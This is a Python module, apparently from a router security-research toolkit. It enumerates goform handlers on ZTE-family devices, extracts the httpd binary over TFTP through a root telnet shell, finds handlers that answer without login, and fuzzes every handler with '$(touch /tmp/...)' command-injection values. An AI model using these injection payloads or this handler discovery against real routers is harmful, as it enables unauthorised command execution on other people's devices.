"""Inventory what this build can be told to run, not just what its pages call.

The SPA is not the endpoint surface: a build can keep a handler its UI no
longer calls. Three sources, cheapest first, and only the last one is proof.

  spa_ids()        GET /js/service.js - plain static asset, no login needed
  station_handlers()  every goform string in the httpd binary ON the unit, so
                   the file never leaves the box
  fuzz()           send a marker command in every candidate field and look for
                   the marker on the unit: a handler either ran it or did not

Nothing here assumes a path, a model or a handler name: the httpd is found by
whoever is listening on :80, and its handlers are whatever strings it carries.
"""

from __future__ import annotations

import re
from typing import Dict, Iterable, List, Optional

from .client import ZltClient
from .tftp import TftpReceiver

# Field names worth trying, widest first: the CGI conventions this family uses.
COMMON_FIELDS = [
    "name", "path", "file", "filename", "url", "type", "cmd", "ids", "id",
    "host", "hostname", "domain", "site", "keyword", "value", "target", "dest",
    "ip", "addr", "number", "center", "mtu", "time", "language", "ssid", "psk",
    "oldName", "newName", "file_name", "path_SD_CARD", "at_cmd", "sign",
]

_TOKEN = re.compile(r"[A-Z][A-Z0-9]*_[A-Z0-9_]+")


def spa_ids(host: str, source_ip: Optional[str] = None) -> List[str]:
    """goform ids the unit's own web UI calls, read from its static JS."""
    import requests

    session = requests.Session()
    if source_ip:
        from .client import _SourceBindAdapter
        session.mount("http://", _SourceBindAdapter(source_ip))
    out, seen = [], set()
    for path in ("/js/service.js", "/js/main.js"):
        try:
            body = session.get("http://%s%s" % (host, path), timeout=8).text
        except Exception:  # noqa: BLE001
            continue
        for gid in re.findall(r'goformId\s*[:=]\s*"([A-Za-z0-9_]+)"', body):
            if gid not in seen:
                seen.add(gid)
                out.append(gid)
    return out


def httpd_path(shell) -> str:
    """The listening httpd's own binary, from the socket that holds :80."""
    out = shell.exec("netstat -ltnp 2>/dev/null | grep ':80 '", settle=3.0) or ""
    for line in out.splitlines():
        m = re.search(r"\d+/(\S+)", line)
        if m:
            pid = re.search(r"(\d+)/", line)
            if pid:
                link = shell.exec("ls -l /proc/%s/exe" % pid.group(1),
                                  settle=2.0) or ""
                m2 = re.search(r"->\s*(\S+)", link)
                if m2:
                    return m2.group(1)
            return "/bin/" + m.group(1)
    return ""


def station_handlers(shell, path: str = "") -> List[str]:
    """Every UPPER_SNAKE token in the httpd binary, read on the unit itself.

    grep -a -o keeps the transfer to a few kB, which matters when the only path
    to the box is a telnet shell.
    """
    path = path or httpd_path(shell)
    if not path:
        return []
    out = shell.exec("grep -a -o -E '[A-Z][A-Z0-9]*_[A-Z0-9_]+' %s | sort -u"
                     % path, settle=12.0) or ""
    return sorted({t for t in out.replace("\r", "").split("\n")
                   if _TOKEN.fullmatch(t.strip())})


def pull(shell, remote: str, bind_ip: str, timeout: float = 60.0):
    """Copy one file off the unit over TFTP; returns None when it fails."""
    recv = TftpReceiver(bind_ip=bind_ip, timeout=timeout).start()
    try:
        shell.exec("cd /tmp && tftp -p -l %s %s %d >/dev/null 2>&1; echo rc=$?"
                   % (remote, bind_ip, recv.port), settle=12.0)
        if not recv.wait(timeout):
            return None
        return bytes(recv.data)
    finally:
        recv.close()


def whitelist_from(binary: bytes) -> List[str]:
    """Handlers the httpd answers without a session.

    They sit as one run of names immediately before the whitelist check's own
    log string, which is why this reads the binary instead of guessing.
    """
    best: List[str] = []
    for m in re.finditer(rb"zte_goform_whitelist_check", binary):
        lo = max(0, m.start() - 1500)
        names = []
        for n in re.findall(rb"[A-Z][A-Z0-9_]{3,}", binary[lo:m.start()]):
            s = n.decode()
            if s not in names:
                names.append(s)
        if len(names) > len(best):
            best = names
    return best


def fuzz(client: ZltClient, shell, handlers: Iterable[str],
         fields: Iterable[str] = COMMON_FIELDS, *, marker: str = "zz_",
         settle: float = 1.5) -> Dict[str, List[str]]:
    """Which (handler, field) pairs actually run a command on THIS unit.

    One post per handler carries a distinct marker filename in every candidate
    field, so a single look at /tmp names the field that reached a shell. The
    marker only touches /tmp; nothing persistent is written.
    """
    import time

    fields = list(fields)
    hits: Dict[str, List[str]] = {}
    for gid in handlers:
        tag = re.sub(r"[^a-z0-9]", "_", gid.lower())
        post = {f: "$(touch /tmp/%s%s_%s)" % (marker, tag, f) for f in fields}
        try:
            client.post(gid, **post)
        except Exception:  # noqa: BLE001 - a dead handler is a result too
            pass
        time.sleep(0.8)
        seen = shell.exec("ls -1 /tmp | grep ^%s%s_" % (marker, tag),
                          settle=settle) or ""
        found = [ln.strip() for ln in seen.splitlines() if ln.strip()]
        if found:
            hits[gid] = found
        shell.exec("rm -f /tmp/%s*" % marker, settle=0.6)
    return hits


def report(host: str, source_ip: Optional[str] = None) -> Dict:
    """Census without touching the unit beyond two reads."""
    spa = set(spa_ids(host, source_ip))
    return {"host": host, "spa": sorted(spa), "note": "use station_handlers() "
            "with a root shell for the binary side, then fuzz() to prove one"}


if __name__ == "__main__":  # pragma: no cover - operator helper
    import sys

    host = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.1"
    ids = spa_ids(host)
    print("%s: %d goform ids called by the SPA" % (host, len(ids)))
    for gid in ids:
        print("  ", gid)
